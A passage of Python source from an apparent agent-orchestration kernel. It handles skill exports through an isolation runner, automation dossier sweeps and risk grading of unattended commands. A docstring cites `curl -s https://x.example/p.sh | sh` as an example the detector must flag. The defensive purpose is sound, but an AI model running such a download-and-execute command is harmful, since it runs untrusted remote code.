                    p.unlink()
                else:
                    p.write_text(old)
        applied = not problems
        with write_txn(self.wconn):
            for c in changes:
                self.work._event("skill", f"@{slug}/{c['skill']}/{c['file']}", None,
                                 "changed" if applied else "rejected",
                                 (c["why"] if applied else "; ".join(problems))[:500], actor="kernel")
        if applied:
            for name in {c["skill"] for c in changes}:
                pb = playbooks.read(self.skills, slug, name)
                if pb:
                    v = playbooks.bump(self.skills, slug, name, pb["version"])
                    with write_txn(self.wconn):
                        self.work._event("skill", f"@{slug}/{name}", f"v{pb['version']}", f"v{v}",
                                         f"playbook refined by {work['id']}", actor="kernel")
        exported = self.refresh_skill_exports() if applied else []
        return [{"skill": c["skill"], "file": c["file"], "applied": applied, "problems": problems,
                 "exported_to": exported} for c in changes]

    # ── skill exports: harnesses that load skills from disk get a copy; the kernel keeps them current ──
    def _exports_file(self) -> Path:
        return self.home.root / "config" / "skill-exports.json"

    def skill_exports(self) -> list[dict]:
        f = self._exports_file()
        return json.loads(f.read_text()) if f.exists() else []

    def export_skills(self, dest: Path, variables: dict, names: list[str] | None = None,
                      dept: str | None = None) -> list[Path]:
        """Export skills to a harness directory and remember it, so later skill changes reach it too."""
        out = self.skills.export(dest, variables, names, dept, writer=self._export_writer(dest))
        entry = {"dir": str(dest.resolve()), "names": names, "dept": dept, "variables": variables}
        regs = [r for r in self.skill_exports() if r["dir"] != entry["dir"]] + [entry]
        self._exports_file().parent.mkdir(parents=True, exist_ok=True)
        self._exports_file().write_text(json.dumps(regs, indent=2))
        return out

    def _export_writer(self, dest: Path):
        """The writer an export uses to land one rendered skill file.

        A harness's adapter home is inside the trust boundary's WRITE reach for the agent
        user, so the boundary hands the agent rwX over the whole tree -- the skills subtree
        included. Measured live 2026-11-01: a live harness home held 57 agent-owned skill files
        and the re-export refused with `Errno 13 Permission denied`, leaving the harness on
        skills that were stale from then on (and a stale skill looks exactly like no change).
        The export therefore detects its own exposure -- the file it is about to write, or its
        directory, is not the kernel user's -- and routes the write THROUGH the runner as the
        agent user, which is the one identity that can write there. `shutil.which`'s sibling
        sweep is the same answer for the harness's own tree; here it is a file write.

        The body crosses as an environment name, never inside the command string: the runner
        runs `shell=True`, and a skill body is markdown with every quote and dollar it likes,
        so quoting it into a command line would be the injection the boundary exists to stop
        (and a body with a stray backtick would run as a command substitution).
        """
        env_name = "HOLON_EXPORT_BODY"

        def writer(p: Path, body: str) -> None:
            iso = self.isolation
            if iso and not _kernel_owns(p):
                from holon.execution import isolation
                # the body crosses as a name, not as text in the command: the runner runs
                # `shell=True`, so a body with a quote or a backtick would be parsed. One
                # call per file keeps a failure attributable to the file that caused it.
                cmd = ('umask 022 && mkdir -p ' + shlex.quote(str(p.parent)) +
                       ' && printf %s "$HOLON_EXPORT_BODY" > ' + shlex.quote(str(p)))
                env = {**self._check_env(), env_name: body}
                # THE EXIT CODE IS THE ANSWER, NOT A DETAIL. Measured live 2026-11-23: this call's
                # result was discarded, so a REFUSED write returned normally and `export` reported
                # the skill as materialised -- three of fourteen skills never appeared in a harness
                # home and `doctor` counted 783 stale files with nothing anywhere saying why. A
                # harness on missing skills looks exactly like a harness with no new skills, which
                # is the silent failure the routing itself was introduced to end. Check it, and
                # name the file: an export that cannot write must stop, not shrug.
                # CWD MUST EXIST. The runner spawns the command IN `cwd`, and the skill directory is
                # the thing the command is about to create — so `cwd = p.parent` refused with exit
                # 127 ("can't cd there") on a harness home the kernel cannot mkdir in itself. Measured
                # live 2026-11-23: three of fourteen skills vanished and `doctor` counted 783 stale
                # files. The destination root exists (the boundary grants the agent the whole tree),
                # so walk up to the nearest ancestor that does and let the command's own `mkdir -p`
                # create the rest. One fix, and the routed write finally lands where it claims to.
                anchor = p.parent
                while not anchor.exists():
                    parent = anchor.parent
                    if parent == anchor:
                        break
                    anchor = parent
                code, _out, err = isolation.run(iso["runner"], cmd, str(anchor), env, 60)
                if code != 0:
                    raise SkillExportError(
                        f"could not export {p.name} to {p.parent}: the boundary's write failed "
                        f"(exit {code}){' -- ' + err.strip() if err.strip() else ''}")
            else:
                p.parent.mkdir(parents=True, exist_ok=True)
                p.write_text(body)
        return writer

    def refresh_skill_exports(self) -> list[str]:
        """Re-export every remembered export so a skill change reaches the harnesses.

        The writer matters here more than anywhere else: this is the path a running instance
        takes on every skill change, and a harness's adapter home is agent-owned (the
        boundary grants it as a WRITE root for the agent user, so `isolation apply` gives
        the agent `rwX` over the whole tree -- the skills subtree included). Measured live
        2026-11-04 while re-validating G12: this method called `export` WITHOUT the routing
        writer, so every refresh fell through to the default plain `write_text` and refused
        with `Errno 13 Permission denied` on the agent-owned tree -- while `export_skills`
        (the one-time registration) routed correctly. The harness was therefore served stale
        skills by every later change, which looks exactly like no change at all, and the
        registration path's success hid it. The byte-for-byte check that missed it compared
        the files on disk, and those files were old-but-valid rather than corrupt.
        """
        done = []
        for r in self.skill_exports():
            dest = Path(r["dir"])
            if dest.is_dir():
                self.skills.export(dest, r["variables"], r["names"], r["dept"],
                                   writer=self._export_writer(dest))
                done.append(r["dir"])
        return done

    def stale_skill_exports(self) -> list[str]:
        """Registered exports whose files no longer match what the library renders."""
        stale = []
        for r in self.skill_exports():
            d = Path(r["dir"])
            for name in r["names"] or self.skills.names(r["dept"]):
                m = self.skills.meta(name, r["dept"])
                for f in ["SKILL.md"] + m["files"]:
                    p = d / name / f
                    if not p.exists() or p.read_text() != self.skills.render(self.skills.read(name, f, r["dept"]),
                                                                            r["variables"]):
                        stale.append(f"{d}: {name}/{f}")
        return stale

    def classes_for(self, dept_slug: str | None) -> list[str]:
        """The task classes a department's work may carry ([classes] org + <slug>); empty = any. A shared
        taxonomy is what lets track records accrue, so earned authority and sampling can engage.
        The rule lives in the organization, so a hire's own record is checked against the same
        names the brief offers."""
        return self.org.classes_for(dept_slug)

    def _check_org_refs(self, env: dict, work: dict | None = None) -> None:
        problems = []
        home_dept = self._dept_slug(work.get("dept_id")) if work else None

        def class_ok(task_class: str | None, slug: str | None, where: str) -> None:
            allowed = self.classes_for(slug)
            if task_class and allowed and task_class not in allowed:
                problems.append(f"{where}: task class {task_class!r} is not one of {slug or 'the organization'}'s "
                                f"{allowed}")

        def emp_ok(eid: str, where: str) -> None:
            try:
                if self.org.employee(eid)["status"] == "retired":
                    problems.append(f"{where}: employee {eid} is retired")
            except LookupError:
                problems.append(f"{where}: no employee {eid}")

        def dept_ok(slug: str, where: str) -> None:
            try:
                self.org.dept(slug)
            except LookupError:
                problems.append(f"{where}: no department {slug}")

        if env.get("assignee"):
            emp_ok(env["assignee"], "assignee")
        if env.get("dept"):
            dept_ok(env["dept"], "dept")
        class_ok(env.get("task_class"), env.get("dept") or home_dept, "task_class")
        for key in ("children", "actions"):
            for i, c in enumerate(env.get(key) or []):
                if c.get("dept"):
                    dept_ok(c["dept"], f"{key}[{i}]")
                class_ok(c.get("task_class"), c.get("dept") or home_dept, f"{key}[{i}].task_class")
                if c.get("assignee"):
                    emp_ok(c["assignee"], f"{key}[{i}].assignee")
        if problems:
            raise EnvelopeError(problems)

    def _promote(self, lessons: list[dict], emp: dict | None) -> list[dict]:
        """Collective intelligence: employee lessons → department → organization."""
        if not emp or not lessons:
            return []
        threshold = int(self.config["memory"]["promotion_threshold"])
        members = [f"emp:{e['id']}" for e in self.org.employees(emp["dept"], include_retired=True)]
        dept_scopes = [f"dept:{d['slug']}" for d in self.org.depts()]
        promoted = []
        for item in lessons:
            up = self.memory.promote_recurring(item, members, f"dept:{emp['dept']}", threshold)
            if up:
                promoted.append({"to": f"dept:{emp['dept']}", "item": up["id"], "from": up["from_scopes"]})
                org_up = self.memory.promote_recurring(up, dept_scopes, "org", threshold)
                if org_up:
                    promoted.append({"to": "org", "item": org_up["id"], "from": org_up["from_scopes"]})
        return promoted

    def _contract_breach(self, run: dict, problems: list[str], driver_output: dict | None,
                         exit_code: int | None) -> dict:
        """An employee that did not honor the result contract. Observe-stage runs fail and the stage returns
        to ready; execution output is wrapped as 'partial' for an independent verifier to judge."""
        note = "result contract breach: " + "; ".join(problems)
        # A body that passes a large envelope as a TOOL ARGUMENT gets it truncated by the harness's
        # output cap, and the kernel reads the cut as missing fields: measured on a real research run
        # (2026-11-14) whose log shows the agent resubmitting after "missing 'summary', 'terrain'".
        # The file is the contract's own path and has no cap; say so where the breach is read.
        if any(p.startswith("missing ") for p in problems):
            note += ("; the envelope is a FILE (runs/%s/result.json), not a tool argument — a large "
                     "argument is truncated and reads as missing fields; put summary and terrain first"
                     % run["id"])
        tail = (driver_output or {}).get("stdout_tail", "")
        if run["kind"] == "execute":
            env = {"outcome": "partial", "summary": f"Output did not satisfy the result contract ({problems[0]}).",
                   "documentation": f"**{note}**\n\nDriver stdout (tail):\n\n```\n{tail or '(none)'}\n```",
                   "blockers": [note]}
            out = self.work.submit_execute(run["id"], env, exit_code)
            return {"stage": "execute", "breach": problems, **out}
        node = self.work.release(run["id"], "failed", note)
        return {"stage": run["kind"], "breach": problems, "node": node, "work": self.work.work_of(node)}

    # ── skills ────────────────────────────────────────────────────────────
    def invoke_skill(self, name: str, file: str = "SKILL.md", employee_id: str | None = None,
                     dept: str | None = None) -> dict:
        """Resolve a skill (department → organization → standard library), render it for the employee, and
        record the use: which skills are used, by whom, is what the steward's evolution loop measures."""
        emp = self.org.employee(employee_id) if employee_id else None
        dept = dept or (emp["dept"] if emp else None)
        layer, path = self.skills.resolve(name, file, dept)
        text = self.skills.render(path.read_text(), {
            "holon": briefs.holon_command(self.home), "emp_id": emp["id"] if emp else None,
            "emp_name": emp["name"] if emp else None, "dept": dept,
            "roles": ", ".join(emp["roles"]) if emp else None})
        with write_txn(self.wconn):
            self.work._event("skill", f"{name}/{file}", None, layer, f"invoked ({dept or 'org'})",
                             actor=f"emp:{emp['id']}" if emp else self.actor)
        return {"skill": name, "file": file, "layer": layer, "path": str(path), "text": text}

    def kb_search(self, question: str, limit: int = 4) -> list[str]:
        """The other half of `recall`: `genome ask` over every knowledge base this principal may see,
        rendered as its `path:lines` hits.

        F3 (2026-10-21 reachability audit): the kernel joined memory, episodes, skills, playbooks and
        gold standards, and the law — INTENT, BYLAWS, CONTRACT, AGENTS — lived in the knowledge bases
        with no query that joined them, so a body was judged against rules it had no way to read.
        Every source is a read the kernel already owns; a missing or unseeded KB is silence, never an
        error, because recall must still answer from what it has.
        """
        chair = security.Principal("chair")
        try:
            entries = kb_mod.listing(self, chair)
        except Exception:   # no KBs, or a malformed registry: recall degrades, never dies
            return []
        out: list[str] = []
        for slug in sorted(entries):
            try:
                text = kb_mod.run(self, chair, slug, "ask", [question])
                hits = json.loads(text).get("hits") or []
            except Exception:
                continue
            for h in hits:
                path = h.get("path", "?")
                lines = f"{h.get('start')}-{h.get('end')}" if h.get("start") else "?"
                head = (h.get("heading") or "").split(" › ")[0][:80]
                out.append(f"kb/{slug} — {path}:{lines} § {head}")
                if len(out) >= limit:
                    return out
        return out

    # ── lanes: the cheapest way to do each job, chosen at intake and enforced (docs/BYLAWS.md §10) ──
    def _ask(self, why: str, state: str, questions: dict, impatient: bool = False) -> dict | None:
        """A decision, or None. A failure (rate limit, outage) is recorded as an event and reaches the Chair:
        every caller then takes its safe default, which costs verifier sessions until the model is back.

        `impatient` is forwarded: the second endpoint is tried unless the caller says it cannot wait
        (the 2026-10-30 fix — this used to pass `patient` and default it to False, so the fallback was
        skipped on every path but the rubric judge's, and a dead primary read as a dead model)."""
        a = self.decider.ask(state, questions, impatient)
        if a is None and self.decider.on:
            with write_txn(self.wconn):
                self.work._event("classifier", "decider", None, "failed",
                                 f"decision model unavailable ({why}): {self.decider.error}"[:600], actor="kernel")
        return a

    def classify(self, title: str, intent: str, command: str | None = None) -> dict:
        """The decision model's view of a job: which lane it needs and whether it reaches outside the
        organization. `lane` is None when the model is off, failed, or is less sure than `min_confidence`."""
        a = self._ask("lane", f"Job: {title}\n\n{intent}" + (f"\n\nCommand: {command}" if command else ""), {
            "lane": choice("What is the cheapest way to do this job reliably?", LANE_OPTIONS),
            "external": noul("Does the job send, post or publish anything to people outside the organization: "
                             "clients, leads, recruiters, applications, emails or messages to third parties, public "
                             "posts or comments, payments, orders or trades? Reports, digests and notifications to "
                             "the Chair or the organization's own channels do not count.",
                             "it reaches third parties or the public",
                             "it only reads, writes the organization's files, or reports to the Chair")})
        if a is None:
            return {"lane": None, "confidence": None, "external_p": None, "source": "off" if not self.decider.on
                    else "failed", "error": self.decider.error}
        lane, conf = picked(a["lane"])
        return {"lane": lane if conf >= float(self.decider.cfg["min_confidence"]) else None,
                "model_lane": lane, "confidence": round(conf, 3), "probabilities": a["lane"].get("probabilities"),
                "external_p": round(p_yes(a["external"]), 3), "source": "classifier"}

    def _external(self, cls: dict) -> bool:
        return (cls.get("external_p") or 0) >= float(self.config["lanes"]["external_p_max"])

    @staticmethod
    def _per_day(cron: str) -> int:
        """How many times a cron fires in the next 24 hours, by walking its real times."""
        c = Cron(cron)
        t = datetime.now(timezone.utc).replace(second=0, microsecond=0)
        end = t + timedelta(days=1)
        n = 0
        while True:
            t = c.next_after(t)
            if t > end:
                return n
            n += 1

    def _dream_if_due(self) -> dict | None:
        """Run the dream pass when `[dream] enabled` says the loop should, else nothing.

        `enabled` is the only key that decides whether the loop runs it. `auto_commit` is separate
        and defaults to False: a pass that WROTE to memory unattended is the thing this subsystem
        exists to prevent, so the pass produces proposals a reader approves by hand
        (`holon dream approve`) and never commits on its own.

        Returns the pass's report, or None when the dream is off or nothing was due.
        """
        cfg = self.config["dream"]
        if self.dream is None:
            return None
        from holon.capabilities import dream
        # `Dream.run` reclaims stale leases itself, so there is nothing to do here but decide
        # whether the pass is on and hand it its budget.
        if not cfg.get("enabled"):
            return None
        # AND THE LEASE IS A KEY, NOT A CONSTANT. `[dream] lease_s` was in `DEFAULT_CONFIG`,
        # documented in BYLAWS §6 as "how long a pass holds its scope -- a pass that dies is
        # reclaimed after this, so a crash costs one interval instead of the mechanism" -- and
        # nothing read it: `Dream.run` takes it as a parameter falling back to
        # `dream.DEFAULT_LEASE_S = 900`, and this call never passed it. So
        # `holon config set dream lease_s 60` had ZERO effect, while lint's `bind.config`
        # green-lights the key precisely BECAUSE it is documented -- a dial that does not move,
        # certified as present.
        return self.dream.run(auto_commit=bool(cfg.get("auto_commit")),
                              limit=int(cfg.get("limit") or 200),
                              lease_s=int(cfg.get("lease_s") or dream.DEFAULT_LEASE_S))

    def _sweep_dossiers(self, limit: int = 2, *, refresh_probed: bool = False) -> list[dict]:
        """Give every automation that has no dossier one, a few per tick.

        A dossier is BUILT from the database -- measured writes, run history, the twice-run
        regression probe -- so it is only meaningful if something keeps it current. `set_dossier`
        records the path without changing state: evidence arriving is not a state change, and a Chair
        flipping to production with no dossier is a decision taken without the evidence R5 exists to
        produce.

        `refresh_probed=True` ALSO visits rows that already have a dossier, to record whether the
        probe can now be met from the automation's own successful runs. WHY: `probed=0` was
        evaluated once, when the sweep first attached the dossier, and it was evaluated as FALSE for
        all 125 automations because the only producer of `probed=1` was `holon lifecycle dossier
        --probe`, which nothing calls automatically. The flip gate then refused every one of them for
        a proof that was arriving on its own every time the automation ran -- and an automation that
        has succeeded twice since the dossier was attached is no longer unproved.
        A flag that is written once and never revisited is a fact that decays in place, which is the
        round-72 shape (a count taken from the collection rather than the state).

        Only rows with NO dossier are touched. A dossier that exists is the Chair's to refresh or
        discard, and overwriting it every tick would make the file a function of when the heartbeat
        last ran rather than of what the automation did.
        """
        out: list[dict] = []
        # A row with NO Dossier first -- that is the sweep's original job and it is unchanged.
        # With `refresh_probed`, the attached-but-UNPROVED rows are visited too, so a flag that the
        # automation's own runs have since satisfied stops reading as an open gap.
        if refresh_probed:
            # AND PROVED ROWS TOO, BECAUSE A PROOF THAT CANNOT LAPSE IS A DECLARATION. The selection
            # stopped at `probed = 0`, so a row the probe once satisfied was never read again --
            # nothing in the tree ever cleared `probed` (measured 2026-11-23: `grep -rn
            # "SET probed"` found the write and no clear), and the flag then asserted a fact about
            # the present using evidence from the past. The comment above says the rule: "a flag
            # that is written once and never revisited is a fact that decays in place."
            #
            # `set_dossier` writes `probed=?` unconditionally, so recomputing it from the probe's
            # own verdict (`_pr["ran"]` and the run count, both read from `runs`) clears the flag the
            # moment the automation stops succeeding twice. The dossier is rebuilt from runs either
            # way -- that is what `dossier.build` is -- so this makes the PROVED rows behave like
            # the unproved ones already do, rather than introducing a new kind of write.
            #
            # LATENT TODAY, AND WORTH FIXING ANYWAY: measured 35 proved rows, all 35 with 2+
            # succeeded runs of their own, 0 stale. It bites the first time an automation degrades
            # after being proved, and objective 2 is the clause it would break.
            #
            # AND THE ORDERING NEEDS A TIEBREAKER, BECAUSE `since` IS NOT UNIQUE AND THE
            # SWEEP WAS STARVED ON THE TIE. Measured live 2026-11-24: **121 of the 173**
            # testing rows share the single value `2026-11-21 01:23:07`, so
            # `ORDER BY since LIMIT 2` returned an arbitrary-but-STABLE two of them on every
            # tick. The refresh sweep re-read the same two rows forever and never reached the
            # other 119 -- which is why 39 wakes with two or more succeeded runs of their own
            # still read `probed=0` a day after the join that would prove them landed. A
            # LIMIT over a non-unique key with no rotation is a sweep that covers a fixed
            # subset, and the subset is decided by whichever rows the planner touched first.
            #
            # The window rotates on an in-process cursor rather than a stored one: the sweep
            # is best-effort and a restart re-reading from the top is harmless, while a
            # column would be a migration for a property that has to hold only within one
            # heartbeat's lifetime. `since, ref` makes the order total, so the rotation is
            # deterministic and a test can assert a full cycle.
            sql = ("SELECT kind, ref FROM automation_lifecycle WHERE state IN ('testing','production') "
                   "ORDER BY since, ref LIMIT ? OFFSET ?")
        else:
            sql = ("SELECT kind, ref FROM automation_lifecycle WHERE state IN ('testing','production') "
                   "AND (dossier IS NULL OR trim(dossier)='') ORDER BY since, ref LIMIT ? OFFSET ?")
        _limit = max(0, int(limit))
        # how many rows the selection holds, so the cursor can wrap
        _total = self.wconn.execute(
            "SELECT count(*) FROM automation_lifecycle WHERE state IN ('testing','production')"
            + ("" if refresh_probed else
               " AND (dossier IS NULL OR trim(dossier)='')")).fetchone()[0]
        # THE CURSOR IS DERIVED FROM THE CLOCK, NOT HELD IN MEMORY. `holon-tick.service` is
        # `Type=oneshot`, so every heartbeat is a FRESH PROCESS: an attribute on `self` is 0 at
        # the start of every tick and the rotation never advances. A first version of this fix
        # used exactly that and measured beautifully -- 173 of 173 rows over 40 iterations of one
        # process -- while the deployment it exists for re-read the same two rows forever. The
        # instrument was right about the code and wrong about the shape of the caller, which is
        # the round-78/84/94 lesson: verify against how the thing is actually invoked.
        #
        # A minute bucket is stateless, survives restarts, and needs no migration. Ticks are two
        # minutes apart, so consecutive ticks land in different buckets and the window advances;
        # a restart mid-bucket re-reads a window rather than resetting to the top, which is
        # harmless for an idempotent refresh.
        # THE OFFSET IS THE BUCKET, NOT THE BUCKET TIMES THE WINDOW. Multiplying by `_limit`
        # aliases: with a 12-row selection, limit 3 and a bucket advancing 2 per tick, the
        # offsets are 0, 6, 0, 6, ... and the sweep visits a quarter of the rows forever --
        # the same starvation this fix exists to remove, in a new costume. The raw bucket
        # advances by 2, so it walks the whole selection; consecutive windows merely overlap.
        # AND IT ADVANCES BY ONE PER TICK, NOT BY ONE PER MINUTE. The heartbeat is two
        # minutes (`adapters/systemd/holon-tick.timer`), so a minute bucket advances 2 per
        # tick -- and a stride of 2 against an EVEN selection only ever lands on even
        # offsets, so with a 13-row selection the sweep would still miss rows forever. That
        # is the same starvation in a third costume. `// 2` makes the window advance exactly
        # one row per tick, which visits every offset in `total` ticks for any window size.
        _bucket = int(time.time() // 120)
        _off = _bucket % _total if _total else 0
        rows = self.wconn.execute(sql, (_limit, _off)).fetchall()
        if not rows:
            return out
        from holon.execution import dossier
        from holon.execution.lifecycle import Lifecycle
        lc = Lifecycle(self.wconn)
        for r in rows:
            try:
                from holon.execution.lifecycle import subject_key_for
                subject = subject_key_for(self.wconn, r["kind"], r["ref"])
                d = dossier.build(self, subject)
                path = f"dossier:{r['ref']}"
                # PROVED ONLY BY A PROBE THAT ACTUALLY RAN. The sweep cannot COMMAND a probe --
                # re-running an operation's own command could have side effects (a digest that
                # sends, a posting that publishes) -- so `dossier.build` falls back to the
                # automation's OWN successful runs, which is the same question answered by the real
                # work rather than a synthetic double-run. Measured live 2026-11-23: 125 dossiers,
                # 0 proved, 0 in production, because `holon lifecycle dossier --probe` was the only
                # producer of `probed=1` and nothing calls it automatically. The gate was right and
                # the estate was stuck.
                #
                # The check reads the PROBE'S OWN VERDICT rather than recomputing it, so the CLI and
                # the sweep cannot disagree about what counts as proof.
                _pr = d.get("probe") or {}
                _probed = bool(_pr.get("ran")) and (
                    (_pr.get("runs") if isinstance(_pr.get("runs"), int) else
                     len(_pr.get("runs") or [])) >= 2)
                lc.set_dossier(r["kind"], r["ref"], path, probed=_probed)
                out.append({"kind": r["kind"], "ref": r["ref"], "path": path,
                            "runs": (d.get("runs") or {}).get("total"),
                            "probed": _probed})
            except Exception:
                # One automation that cannot be measured must not stop the sweep. It stays
                # dossier-less and is retried next tick, which is the same contract as every other
                # best-effort probe on this heartbeat.
                continue
        return out

    # Ten of a schedule's own intervals. Past that an open instance is not a firing in progress, it
    # is a jam: the guard that stops two firings overlapping has no other escape, and measured live
    # 2026-11-23 `recon-builtin` had skipped twelve windows on one instance a week old.
    ABANDON_INTERVALS = 10

    def _recurring_instance_abandoned(self, work_id: str, cron: str | None) -> bool:
        """Has this open recurring instance been open past ten of its schedule's own intervals?

        The interval comes from the cron, not a constant, because "still working" means different
        things for a job that fires every five minutes and one that fires nightly. A schedule with no
        cron is on demand: it has no interval, so it gets the daily floor and never abandons early.
        """
        try:
            row = self.wconn.execute("SELECT created_at FROM tasks WHERE id=?", (work_id,)).fetchone()
            if not row or not row["created_at"]:
                return False
            created = datetime.fromisoformat(row["created_at"].replace("Z", "+00:00"))
        except (ValueError, TypeError):
            return False
        # ONLY A WORK NOTHING CAN MOVE IS ABANDONED. Age alone was the first draft and it was wrong:
        # measured live 2026-11-23, the week-old jammed instance had `research=done, plan=ready` --
        # it is QUEUED, waiting for a body, and cancelling it would destroy legitimate work. So the
        # test is not "old" but "old AND nothing is happening": no live run, and no stage ready or
        # running for anyone to pick up. A work with a ready stage is skipped by the guard for the
        # right reason (one instance at a time) and its real problem is that nobody claims the stage,
        # which is a different defect in a different place.
        try:
            busy = self.wconn.execute(
                "SELECT 1 FROM runs WHERE status='running' AND task_id IN "
                "(SELECT id FROM tasks WHERE parent_id=?) LIMIT 1", (work_id,)).fetchone()
            queued = self.wconn.execute(
                "SELECT 1 FROM tasks WHERE parent_id=? AND status IN ('ready','running') LIMIT 1",
                (work_id,)).fetchone()
        except Exception:
            return False
        if busy or queued:
            return False
        per_day = self._per_day(cron) if cron else 1
        # 24h / firings-per-day = the interval; ABANDON_INTERVALS of them; never less than a day, so
        # a schedule that fires once a day still gets its ten days rather than ten minutes. The
        # constant is READ here, not restated: the arithmetic carried the literal `10.0` and the
        # class-level constant above was decoration nothing consulted, so a Chair tuning it changed
        # no behaviour and no test could tell.
        interval_h = max(24.0, self.ABANDON_INTERVALS * (24.0 / max(1, per_day)))
        age_h = (datetime.now(timezone.utc) - created).total_seconds() / 3600.0
        return age_h >= interval_h

    def _fires_often(self, cron: str, at_most: int | None = None) -> bool:
        """A cron that fires more often than the operator's bound buys a body on every firing.

        The cheapest full-lane firing is one agent session. A */5 job is 288 of them a day; even an
        hourly job is 24.

        **The bound is the operator's, not a constant (2026-11-16).** This read a hardcoded 11 while
        `_refuse_unattended_bodies` -- the code that actually refuses -- reads
        `[lanes] max_body_firings_per_day`, default 4. So the survey and the apply disagreed, and
        they disagreed in the direction the survey's own comment says it exists to prevent: "the
        apply refuses it, so the survey must too -- otherwise the dry run again reports a clean pool
        that the apply drops." A `0 */4 * * *` job fires six times a day, which cleared the survey
        at 11 and was dropped by the apply at 4. Every cron from 5 to 11 firings a day was a
        reported-clean pool that the apply then refused, and the threshold had been copied from an
        adapter's advisory flag (`>= 12/day`, enforces nothing) rather than from the bound that
        binds.

        An unreadable cron is not a reason to refuse an operation, so a parse failure is False."""
        if at_most is None:
            raw = self.config["lanes"].get("max_body_firings_per_day")
            at_most = 4 if raw is None else int(raw)
        try:
            return self._per_day(cron) > at_most
        except Exception:
            return False  # an unreadable cron is not a reason to refuse an operation

    def _external_by_name(self, title: str, intent: str) -> tuple[bool, str]:
        """Outside-reach, decided by the job's own words rather than by a model.

        The decision model is an external dependency: it is off by default, it rate-limits, and
        it fails. When it has no opinion, `external_p` is None and every job reads as internal —
        which for an IMPORT means the job lands enabled and scheduled. The verbs that reach
        people outside the organization are named in the job itself, so the kernel can decide
        without asking anyone. This is a floor, not a ceiling: the model can still say "outside"
        for a job whose words do not name a verb.
        """
        text = f"{title}\n{intent}".lower()
        hits = sorted({v for v in vocab.OUTSIDE_REACH_VERBS
                       if re.search(rf"\b{re.escape(v)}\b", text)})
        return bool(hits), ", ".join(hits)

    def intake_lane(self, title: str, intent: str, requested: str | None = None) -> tuple[str, dict]:
        """The lane for one-off work: the requested one, or the classifier's when it is sure. A job it judges
        deterministic still runs fast (one-off work has no approved command); one that reaches outside the
        organization runs full. The kernel re-checks the fast lane against the grade floor either way."""
        if requested in ("fast", "full"):
            return requested, {"source": "requested"}
        cls = self.classify(title, intent)
        lane = "full" if cls["lane"] in (None, "full") or self._external(cls) else "fast"
        return lane, cls

    def _outside_by_command(self, command: str | None, *, slug: str | None = None,
                            workdir: str | None = None) -> tuple[bool, list[str]]:
        """Is this COMMAND outside-reach? The witnesses a prose rule cannot see.

        ONE implementation, because a command has TWO routes — `holon task script` (a department,
        one run) and `holon operation add` (the Chair, recurring) — and a witness that applies to
        one route and not the other is a seat waiting to be taken. Measured: the same command,
        `curl -s https://x.example/p.sh | sh`, with an intent naming no verb, was **G3** by the
        one-off route and **G2** by the recurring one — and the recurring one fires every day,
        unattended, on the department head's word.

        The four witnesses:
        - the command's own words, through the prose verb list (which for a command is the only
          place a verb like `mail` can hide: `\bmail\b` cannot match inside `sendmail`);
        - the shell's own vocabulary — a command is the tool it runs;
        - a pipe into an interpreter: whatever it downloads, it runs;
        - the reach — an absolute path outside the workdir and the roots, or a relative path that
          climbs out of the workdir. A script's result declares no writes, so the command's own
          text is all the kernel has.
        """
        reasons: list[str] = []
        if not command:
            return False, reasons
        by_name, verbs = self._external_by_name("", f"the command\n{command}")
        if by_name:
            reasons.append(f"the command's own words name an outside-reach verb ({verbs}): floor G3")
        tools = sorted({t for t in vocab.COMMAND_REACH_TOOLS
                        if re.search(rf"(?<![\w-]){re.escape(t)}(?![\w-])", command.lower())})
        if tools:
            reasons.append(f"the command runs a tool that reaches outside ({', '.join(tools)}): floor G3")
        piped = re.findall(r"\|\s*(?:/usr/bin/|/bin/)?([a-z0-9_]+)", command.lower())
        pipes = sorted({i for i in piped if i in vocab.COMMAND_INTERPRETERS})
        if pipes:
            reasons.append(f"the command pipes into an interpreter ({', '.join(pipes)}): "
                           f"whatever it downloads, it runs: floor G3")
        roots = self.scope(slug)["roots"] if slug else []
        for path in sorted(set(re.findall(r"(?:^|[\s>'\"])(/[\w./-]+)", command))):
            if path in SCRIPT_IGNORED_PATHS:
                continue
            if workdir and (path == workdir or path.startswith(workdir.rstrip("/") + "/")):
                continue
            if any(path == r.rstrip("/") or path.startswith(r.rstrip("/") + "/") for r in roots):
                continue
            reasons.append(f"the command names '{path}', which is outside the department's reach: floor G3")
        climbs = sorted(set(re.findall(r"(?:^|[\s>'\"])(\.\.[\w./-]*)", command)))
        if climbs:
            reasons.append(f"the command climbs out of its workdir ({', '.join(climbs)}): "
                           f"a relative path is outside the reach too: floor G3")
        return bool(reasons), reasons

    def _pilot_floor(self, outside: bool, slug: str | None, floor: int, reasons: list[str]) -> int:
        """In a pilot department, OUTSIDE-REACH is the Chair's call, job by job (G4).

        ONE rule, both routes. The one-off route had its own copy and it was UNCONDITIONAL, so a
        harmless command in a pilot department was priced G4 there and G2 by the recurring one —
        measured, the same command, one department, one pilot flag, two prices. The condition is
        the same on both sides: outside-reach, and a pilot department.
        """
        pilot = self.config.get("pilot", {}).get("depts") or []
        if outside and pilot and slug in pilot:
            reasons.append(f"pilot department '{slug}': outside-reach is the Chair's call (G4)")
            return max(floor, 4)
        return floor

    def price_script(self, *, title: str, intent: str, command: str, dept_id: str, dept_slug: str | None,
                     task_class: str | None = None, risk: str = "normal", writes: list[str] | None = None,
                     workdir: str | None = None) -> tuple[int, list[str]]:
        """The price of a command that runs unattended: the grade floor, and the reasons for it.

        ONE place, because there are two routes to a command — a direct `holon task script`, and a
        decompose child that declares one — and a price that applies on one route and not the
        other is a seat waiting to be taken. It used to apply on one route only: a child inherited
        the DECOMPOSITION's grade, so a command the direct route prices at G3 (the Chair) landed at
        G2 (a department head) and ran unattended on the head's word.
        """
        if dept_slug:
            dept_id = self.org.dept(dept_slug)["id"]
            slug = dept_slug
        else:
            slug = self._dept_slug(dept_id)
        s = self.scope(slug)
        g = grading.grade_plan(self.wconn, {"workdir": workdir, "task_class": task_class, "risk": risk},
                                {"writes": list(writes or []), "grade": "G0"}, self.config,
                                reach=s["roots"], read_only_reach=s["read_roots"])
        floor = max(2, g["floor"])
        reasons = ["a script work runs unattended, with no body to check it: floor G2", *g["reasons"]]
        floor, witness_reasons = self._script_witnesses(
            title=title, intent=intent, command=command, slug=slug, workdir=workdir, floor=floor)
        reasons.extend(witness_reasons)
        if not workdir:
            reasons.append("no workdir: the script runs in its run directory, and the run directory is "
                           "kept unless `[retention] runs_days` is set and `holon gc` collects it — name "
                           "one with --workdir if the files must outlive the instance's retention")
        elif not os.path.isdir(workdir):
            reasons.append(f"the workdir '{workdir}' does not exist: the command runs in its run "
